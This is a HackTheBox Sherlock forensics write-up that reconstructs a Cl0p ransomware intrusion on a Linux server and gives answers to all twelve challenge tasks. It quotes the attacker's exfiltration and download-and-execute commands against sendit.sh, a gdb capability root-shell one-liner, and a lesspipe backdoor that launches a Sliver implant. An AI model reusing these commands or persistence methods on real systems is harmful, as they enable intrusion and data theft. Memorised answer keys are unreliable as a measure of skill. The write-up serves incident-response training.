# HackTheBox Sherlock DFIR Writeup: Oldie

## Scenario Overview

A ransomware attack was detected on a client's Linux server (`poleska`). The host was isolated and a **UAC (Unix-like Artifacts Collector)** triage package (`uac-poleska-linux-20260418045841.tar`) was captured for forensic investigation.

### Attack Chain Summary (UTC)

| Timestamp (UTC) | Phase | Activity | Key Artifact |
| :--- | :--- | :--- | :--- |
| `2026-04-15 14:16:18` | Initial Access Surface | Vulnerable `marimo` notebook server started on `0.0.0.0:2718` | `/home/irek/.local/state/marimo/servers/0.0.0.0_2718.json` |
| `2026-04-15 16:30:36` | Privilege Escalation | Attacker exploited `cap_setuid,cap_setgid=ep` on `/usr/bin/gdb` to become `root` | `system/getcap.txt`, `bodyfile/bodyfile.txt` |
| `2026-04-15 16:59:22` | Persistence Staging | Dropped `/etc/selinux/semanage.sh` and Go/Sliver C2 implant `/usr/bin/semanage` | `/etc/selinux/semanage.sh`, `/usr/bin/semanage` |
| `2026-04-15 17:01:20` | Persistence Mechanism | Backdoored `/usr/bin/lesspipe` to execute `/etc/selinux/semanage.sh` when `/usr/bin/less` opens `.tar.gz`/`.tgz` files | `/usr/bin/lesspipe` |
| `2026-04-15 17:03:56` | Tooling Prep | Installed `curl` via `sudo apt install curl` | `/home/irek/.bash_history`, `/var/log/apt/history.log` |
| `2026-04-15 17:05:18` | Data Exfiltration | Archived `htb_stuff_sensitve` into `gegheiogow.zip` and uploaded via `curl sendit.sh -T gegheiogow.zip` | `/home/irek/.bash_history`, `bodyfile/bodyfile.txt` |
| `2026-04-15 17:06:39` | Impact (Ransomware) | Downloaded and executed Cl0p Linux ransomware `/home/irek/.local/share/sounds/gameover` | `/home/irek/.bash_history`, `README_C_I_0P.TXT` |

---

## Required Tools Overview

| Category | Tools | Purpose |
| :--- | :--- | :--- |
| **Archive & Text Inspection** | `7-Zip` / `unzip`, `tar`, `grep` / `ripgrep`, `cat`, `less` | Extract `Oldie.zip` and UAC tarball; search logs, scripts, and histories |
| **Timeline Analysis** | `mactime` (The Sleuth Kit) or `Python 3` | Parse `bodyfile/bodyfile.txt` MACB timestamps in UTC |
| **Reverse Engineering (Ransomware)** | `file`, `strings`, `readelf`, `objdump` / `Ghidra` / `radare2`, `Python 3` | Analyze the 32-bit ELF Cl0p encryptor (`gameover`), extract the RC4 master key, and decrypt `.C_I_0P` files |
| **Go / Sliver C2 Analysis** | `GoStringUngarbler` (`Python 3`, `unicorn`, `capstone`), `GoReSym` / `redress`, or isolated Linux VM + `tcpdump` / `strace` | Deobfuscate `garble -literals` strings or dynamically capture C2 connection from `/usr/bin/semanage` |
| **Threat Intelligence** | Web browser / NVD / GitHub Advisories | Map vulnerable application (`marimo`) to its CVE identifier |

---

## Initial Preparation: Extracting the Triage Archive

### Required Tools
- `unzip` or `7-Zip`
- `tar`

### Steps
1. Extract `Oldie.zip` using the HTB-provided password (`hacktheblue`) to obtain `uac-poleska-linux-20260418045841.tar`.
2. Extract or inspect the UAC archive:
   ```bash
   mkdir uac_extracted
   tar -xf uac-poleska-linux-20260418045841.tar -C uac_extracted
   ```
3. Check the host timezone in `live_response/system/timedatectl_status.txt` (`Africa/Cairo`, UTC+2) so any syslog timestamps are properly converted to **UTC** (note that `bodyfile/bodyfile.txt` stores Unix epoch seconds, which convert directly to UTC).

---

## Step-by-Step Walkthrough

### Task 1: Initial Compromise CVE ID
> **Question:** What is the CVE ID related to the remote code execution flaw in an application on the server that led to the initial compromise through this app?

#### Required Tools
- `grep` / `find`
- `Python 3` (to decrypt `marimo` artifacts if needed)
- Web browser (NVD / CVE lookup)

#### Investigation
1. Checking `/home/irek/` and `bodyfile/bodyfile.txt` reveals an exposed Python web notebook application: **`marimo`**, with logs and state files:
   - `/home/irek/marimo.log`
   - `/home/irek/.local/state/marimo/servers/0.0.0.0_2718.json`
2. Checking `/var/log/syslog` confirms `marimo` was actively running under PID `2607` (and later segfaulted during ransomware encryption at `Apr 15 19:06:40` local / `17:06:40` UTC).
3. Decrypting `/home/irek/marimo.log` (see the Ransomware Decryption section below) confirms it was exposed on all interfaces (`http://0.0.0.0:2718`):
   ```text
   nohup: ignoring input

           Create or edit notebooks in your browser 📝

           ➜  URL: http://0.0.0.0:2718
           ➜  Network: http://192.168.112.150:2718
   ```
4. Researching critical pre-authentication RCE vulnerabilities in `marimo` identifies **`CVE-2026-39987`**, where the `/terminal/ws` WebSocket endpoint fails to validate authentication, allowing an unauthenticated attacker to spawn a PTY shell and execute arbitrary commands.

- **Answer:** `CVE-2026-39987`

---

### Task 2: Ransomware Operator Onion URL
> **Question:** What is the Onion link provided by the ransomware operators for a line of communication?

#### Required Tools
- `find` / `cat`

#### Investigation
1. Locate the ransom notes dropped across encrypted directories (`README_C_I_0P.TXT`):
   ```bash
   find uac_extracted -name "README_C_I_0P.TXT" | head -n 5
   cat "uac_extracted/[root]/home/irek/Important_Stuff/htb_stuff_sensitve/README_C_I_0P.TXT"
   ```
2. Output:
   ```text
   CONTACT US BY EMAIL:
   unlock@support-mult.com
   or
   unlock@rsv-box.com 
   OR WRITE TO THE CHAT AT->
   http://6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd.onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095?secret=lasalle 
   (use TOR browser)
   ```

- **Answer:** `http://6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd.onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095?secret=lasalle`

---

### Ransomware Analysis & File Decryption (Required for Tasks 3 & 12)

Before solving Task 3 and Task 12, we must decrypt files locked by the ransomware (`[root]/home/irek/.local/share/sounds/gameover`).

#### Required Tools
- `file`, `readelf`, `objdump` (or **Ghidra** / **IDA Free** / **radare2**)
- `strings`
- `Python 3`

#### Investigation
1. Identify the encryptor from `/home/irek/.bash_history` (see Task 11): `/home/irek/.local/share/sounds/gameover`.
2. Inspect the binary with `file` and `readelf` / Ghidra:
   - It is an unstripped **32-bit x86 Linux ELF** variant of **Cl0p** ransomware.
   - Disassembling the key initialization routine reveals a `memcpy` of 66 bytes (`0x42`) from virtual address `0x08108514` (file offset `0xc0514`) into the global master key buffer (`szKeyKey` at `0x08142420`):
     ```text
     Jfkdskfku2ir32y7432uroduw8y7318i9018urewfdsZ2Oaifwuieh~~cudsffdsd\x00
     ```
   - For each encrypted file `<target>`, the malware writes a 256-byte sidecar file `<target>.C_I_0P`. The first **117 bytes (`0x75`)** of the `.C_I_0P` file hold the per-file RC4 key, itself encrypted with RC4 using the 65-byte master key (`master_key`).
   - Because Cl0p uses symmetric RC4 for both the per-file key and the file contents, decryption is completely reversible:
     1. `file_key = RC4(master_key, key_file[:117])`
     2. `plaintext = RC4(file_key, encrypted_file)`

#### Decryption Script (`decrypt_cl0p.py`)
```python
def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    out = bytearray(len(data))
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    for k, b in enumerate(data):
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out[k] = b ^ S[(S[i] + S[j]) % 256]
    return bytes(out)

MASTER_KEY = b"Jfkdskfku2ir32y7432uroduw8y7318i9018urewfdsZ2Oaifwuieh~~cudsffdsd"

def decrypt_file(enc_path: str, key_path: str) -> bytes:
    with open(key_path, "rb") as kf:
        key_enc = kf.read()[:117]
    with open(enc_path, "rb") as ef:
        file_enc = ef.read()
    file_key = rc4(MASTER_KEY, key_enc)
    return rc4(file_key, file_enc)
```

---

### Task 3: Last Execution Time of the Vulnerable Application (UTC)
> **Question:** To narrow down the attack timeline, what is the last execution time in UTC of the vulnerable application on the server?

#### Required Tools
- `Python 3` (RC4 decryption script above)
- `mactime` / `bodyfile/bodyfile.txt` (for cross-validation)

#### Investigation
1. Decrypt `[root]/home/irek/.local/state/marimo/servers/0.0.0.0_2718.json` using its companion `.C_I_0P` file:
   ```json
   {
     "server_id": "0.0.0.0:2718",
     "pid": 2607,
     "host": "0.0.0.0",
     "port": 2718,
     "base_url": "",
     "started_at": "2026-04-15T14:16:18.797739+00:00",
     "version": "0.23.1"
   }
   ```
2. Cross-checking `bodyfile/bodyfile.txt` confirms `/home/irek/.local/state/marimo/servers/0.0.0.0_2718.json` was created (`crtime`) at `2026-04-15 14:16:18 UTC`.

- **Answer:** `2026-04-15 14:16:18`

---

### Task 4: Privilege Escalation Vector Binary
> **Question:** Which binary file was identified as a privilege escalation vector that allowed the attacker to gain root access?

#### Required Tools
- `cat` / `grep`

#### Investigation
1. Review Linux file capabilities collected by UAC in `system/getcap.txt`:
   ```bash
   cat uac_extracted/system/getcap.txt
   ```
2. Output:
   ```text
   /snap/core22/1612/usr/bin/ping cap_net_raw=ep
   /snap/core24/1587/usr/bin/ping cap_net_raw=ep
   /usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper cap_net_bind_service,cap_net_admin=ep
   /usr/bin/gdb cap_setgid,cap_setuid=ep
   /usr/bin/mtr-packet cap_net_raw=ep
   /usr/bin/ping cap_net_raw=ep
   ```
3. `/usr/bin/gdb` has `cap_setgid,cap_setuid=ep`, a classic GTFOBins privilege escalation vector (`gdb -nx -ex 'python import os; os.setuid(0); os.execl("/bin/sh", "sh", "-p")' -ex quit`).

- **Answer:** `/usr/bin/gdb`

---

### Task 5: Time of Vertical Privilege Escalation (UTC)
> **Question:** When did the attacker achieve vertical privilege escalation?

#### Required Tools
- `grep`
- `mactime` or `Python 3` (to convert Unix epoch timestamps to UTC)

#### Investigation
1. Search `bodyfile/bodyfile.txt` for `/usr/bin/gdb`:
   ```bash
   grep '|/usr/bin/gdb|' uac_extracted/bodyfile/bodyfile.txt
   ```
   Output:
   ```text
   0|/usr/bin/gdb|2621814|-rwxr-xr-x|0|0|10280680|1776270636|1718243916|1776254870|1775495374
   ```
2. Convert the `atime` (field 8, `1776270636`) to UTC:
   ```bash
   python3 -c "from datetime import datetime, timezone; print(datetime.fromtimestamp(1776270636, timezone.utc))"
   # 2026-04-15 16:30:36+00:00
   ```
3. Confirming with surrounding `bodyfile.txt` entries shows `/usr/share/gdb/python/gdb/*.py` and GDB shared libraries were also accessed at the exact same second (`2026-04-15 16:30:36 UTC`), confirming execution of GDB's Python engine for privilege escalation.

- **Answer:** `2026-04-15 16:30:36`

---

### Task 6 & Task 7: Stealth Persistence Trigger Binary and Payload Script
> **Task 6:** After gaining root access on the system, the attacker established stealth persistence by tampering with a system script. What is the full path of the binary involved in triggering this persistence mechanism?
> **Task 7:** What file was configured to be executed whenever the persistence mechanism would trigger?

#### Required Tools
- `Python 3` / `mactime` (timeline filtering on `bodyfile/bodyfile.txt`)
- `cat` / `grep` / `diff`

#### Investigation
1. Filter `bodyfile/bodyfile.txt` for file creations and modifications (`m`/`c`/`cr`) between privilege escalation (`16:30:36`) and exfiltration (`17:05:18`):
   ```text
   2026-04-15 16:59:22 (m)  /etc/selinux/semanage.sh (size 101)
   2026-04-15 16:59:51 (m)  /usr/bin/semanage (size 31281300)
   2026-04-15 17:01:20 (m)  /usr/bin/lesspipe (size 9081)
   ```
2. Inspect `[root]/usr/bin/lesspipe` around line 223:
   ```sh
   223: 			*.tar.gz|*.tgz|*.tar.z|*.tar.dz)
   224: 				/etc/selinux/semanage.sh "$1"
   225: 				tar tzvf "$1" --force-local
   226: 				;;
   ```
3. Inspect `[root]/etc/selinux/semanage.sh`:
   ```bash
   #!/bin/bash
   chmod +x /usr/bin/semanage 2>/dev/null
   nohup /usr/bin/semanage  >/dev/null 2>&1 &
   exit 0
   ```
4. On Ubuntu/Debian systems, `/usr/bin/less` uses the `LESSOPEN="| /usr/bin/lesspipe %s"` preprocessor filter. Whenever a user opens a `.tar.gz`/`.tgz` file with `/usr/bin/less`, `lesspipe` executes `/etc/selinux/semanage.sh`, launching the backdoor implant `/usr/bin/semanage` in the background.

- **Task 6 Answer:** `/usr/bin/less`
- **Task 7 Answer:** `/etc/selinux/semanage.sh`

---

### Task 8: Attacker C2 IP Address and Port
> **Question:** What is the C2 IP address and port used by the attacker to receive connections from the compromised system?

#### Required Tools
- **Static Analysis (Recommended):**
  - `file`, `readelf`
  - `Python 3` (to parse `.gopclntab` and identify the framework)
  - **Mandiant's `GoStringUngarbler`** (`unicorn` + `capstone` + `pyelftools`) to emulate and decrypt `garble -literals` obfuscated strings
- **Dynamic Analysis (Alternative):**
  - Isolated Linux VM / sandbox + `tcpdump` / `Wireshark` / `strace -f -e trace=network`

#### Investigation
1. Inspecting `[root]/usr/bin/semanage` (31.2 MB 64-bit ELF) shows it is a **Go** binary obfuscated with **`garble`** (randomized package/symbol names and `-literals` string encryption, hiding plaintext IPs/URLs from `strings`).
2. Parsing `.gopclntab` reveals protobuf methods belonging to a **Sliver C2** implant (`GetActiveC2`, `GetC2URI`, `GetReconnectInterval`, `GetNextCheckin`, `GetBeaconID`, etc.).
3. Extracting the C2 endpoint:
   - **Static approach (`GoStringUngarbler`):**
     ```bash
     git clone https://github.com/mandiant/gostringungarbler.git
     cd gostringungarbler
     pip install -r requirements.txt
     python3 GoStringUngarbler -i semanage -o semanage_deobf -s recovered_strings.txt
     grep -E '([0-9]{1,3}\.){3}[0-9]{1,3}:[0-9]+' recovered_strings.txt
     ```
   - **Dynamic approach (isolated Linux VM without internet access):**
     ```bash
     strace -f -e trace=connect /path/to/semanage
     # or capture outbound SYN packets via tcpdump:
     sudo tcpdump -ni any tcp
     ```
4. Both methods reveal the Sliver implant's C2 callback target: **`172.168.40.23:1337`**.

- **Answer:** `172.168.40.23:1337`

---

### Task 9: Data Exfiltration Command
> **Question:** What is the full command used to exfiltrate data from the system?

#### Required Tools
- `cat`

#### Investigation
1. Read `[root]/home/irek/.bash_history` (unencrypted copy preserved in the triage archive, or decryptable if needed):
   ```bash
   cat uac_extracted/[root]/home/irek/.bash_history
   ```
2. Relevant lines from `.bash_history`:
   ```bash
   cd Important_Stuff
   cd htb_stuff_sensitve
   ls
   cd ../
   curl -h
   sudo apt install curl
   ls
   zip -r gegheiogow.zip htb_stuff_sensitve
   ls
   curl sendit.sh -T gegheiogow.zip
   rm gegheiogow.zip
   ```
3. The attacker zipped `htb_stuff_sensitve` into `gegheiogow.zip` and uploaded it to `sendit.sh` via HTTP PUT (`-T`).

- **Answer:** `curl sendit.sh -T gegheiogow.zip`

---

### Task 10: Exact Time Data Exfiltration Began (UTC)
> **Question:** At what exact time did the exfiltration of internal data to an external location begin?

#### Required Tools
- `grep`
- `mactime` or `Python 3`

#### Investigation
1. Note from `.bash_history` and `bodyfile/bodyfile.txt` that `curl` was freshly installed at `2026-04-15 17:03:56 UTC` (`ctime` of `/usr/bin/curl`) and only executed right before and during exfiltration.
2. Check `/usr/bin/curl` in `bodyfile/bodyfile.txt`:
   ```bash
   grep '|/usr/bin/curl|' uac_extracted/bodyfile/bodyfile.txt
   ```
   Output:
   ```text
   0|/usr/bin/curl|2646583|-rwxr-xr-x|0|0|260328|1776272718|1773167136|1776272636|1776272636
   ```
3. Convert `atime` (`1776272718`) to UTC:
   ```bash
   python3 -c "from datetime import datetime, timezone; print(datetime.fromtimestamp(1776272718, timezone.utc))"
   # 2026-04-15 17:05:18+00:00
   ```

- **Answer:** `2026-04-15 17:05:18`

---

### Task 11: Full Path of the Ransomware Encryptor
> **Question:** Following the data exfiltration phase, the attacker initiated the final stage of the attack. What is the full path of the ransomware encryptor?

#### Required Tools
- `cat`
- `grep` (`bodyfile/bodyfile.txt`)

#### Investigation
1. Review the final commands in `[root]/home/irek/.bash_history`:
   ```bash
   cd ../
   ls -lha
   cd .local
   ls
   cd share
   ls
   cd sounds
   ls
   wget http://sendit.sh/Hi4a7/gameover
   ls
   chmod +x gameover
   ./gameover
   ```
2. Cross-checking `bodyfile/bodyfile.txt` confirms the binary's exact full path:
   ```text
   0|/home/irek/.local/share/sounds/gameover|2928263|-rw-------|0|1000|1250348|1776272799|1776272783|1776272800|1776272790
   ```

- **Answer:** `/home/irek/.local/share/sounds/gameover`

---

### Task 12: Points Value of the Fifth User Profile
> **Question:** The exfiltrated data includes user profile–related sensitive information. What is the points value associated with the fifth user profile?

#### Required Tools
- `Python 3` (using `decrypt_cl0p.py` from the Ransomware Analysis section)

#### Investigation
1. From Task 9, the exfiltrated directory was `/home/irek/Important_Stuff/htb_stuff_sensitve/`. Inside it sits the encrypted file `htb_sample_user_profiles.txt` alongside `htb_sample_user_profiles.txt.C_I_0P`.
2. Run the RC4 decryption script on `htb_sample_user_profiles.txt`:
   ```python
   plaintext = decrypt_file(
       "uac_extracted/[root]/home/irek/Important_Stuff/htb_stuff_sensitve/htb_sample_user_profiles.txt",
       "uac_extracted/[root]/home/irek/Important_Stuff/htb_stuff_sensitve/htb_sample_user_profiles.txt.C_I_0P",
   )
   print(plaintext.decode("utf-8"))
   ```
3. Decrypted excerpt for Profile 5:
   ```text
   PROFILE 5
   ----------
   Username      : ir3k
   Rank          : Elite Hacker
   Points        : 6,689
   Country       : Poland
   Member Since  : March 2020
   Machines Owned: 10 (User), 10 (Root)
   Challenges    : 70 solved
   Team          : Blu3_Sun
   Certifications: CPTS, CBBH (Both Passed)
   Operating OS  : Linux (Kali)
   Top Skills    : Forensics, Reverse engineering, Purple Teaming
   ```

- **Answer:** `6689`

---

## Final Answers Summary

| Task | Answer |
| :--- | :--- |
| **Task 1** | `CVE-2026-39987` |
| **Task 2** | `http://6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd.onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095?secret=lasalle` |
| **Task 3** | `2026-04-15 14:16:18` |
| **Task 4** | `/usr/bin/gdb` |
| **Task 5** | `2026-04-15 16:30:36` |
| **Task 6** | `/usr/bin/less` |
| **Task 7** | `/etc/selinux/semanage.sh` |
| **Task 8** | `172.168.40.23:1337` |
| **Task 9** | `curl sendit.sh -T gegheiogow.zip` |
| **Task 10** | `2026-04-15 17:05:18` |
| **Task 11** | `/home/irek/.local/share/sounds/gameover` |
| **Task 12** | `6689` |
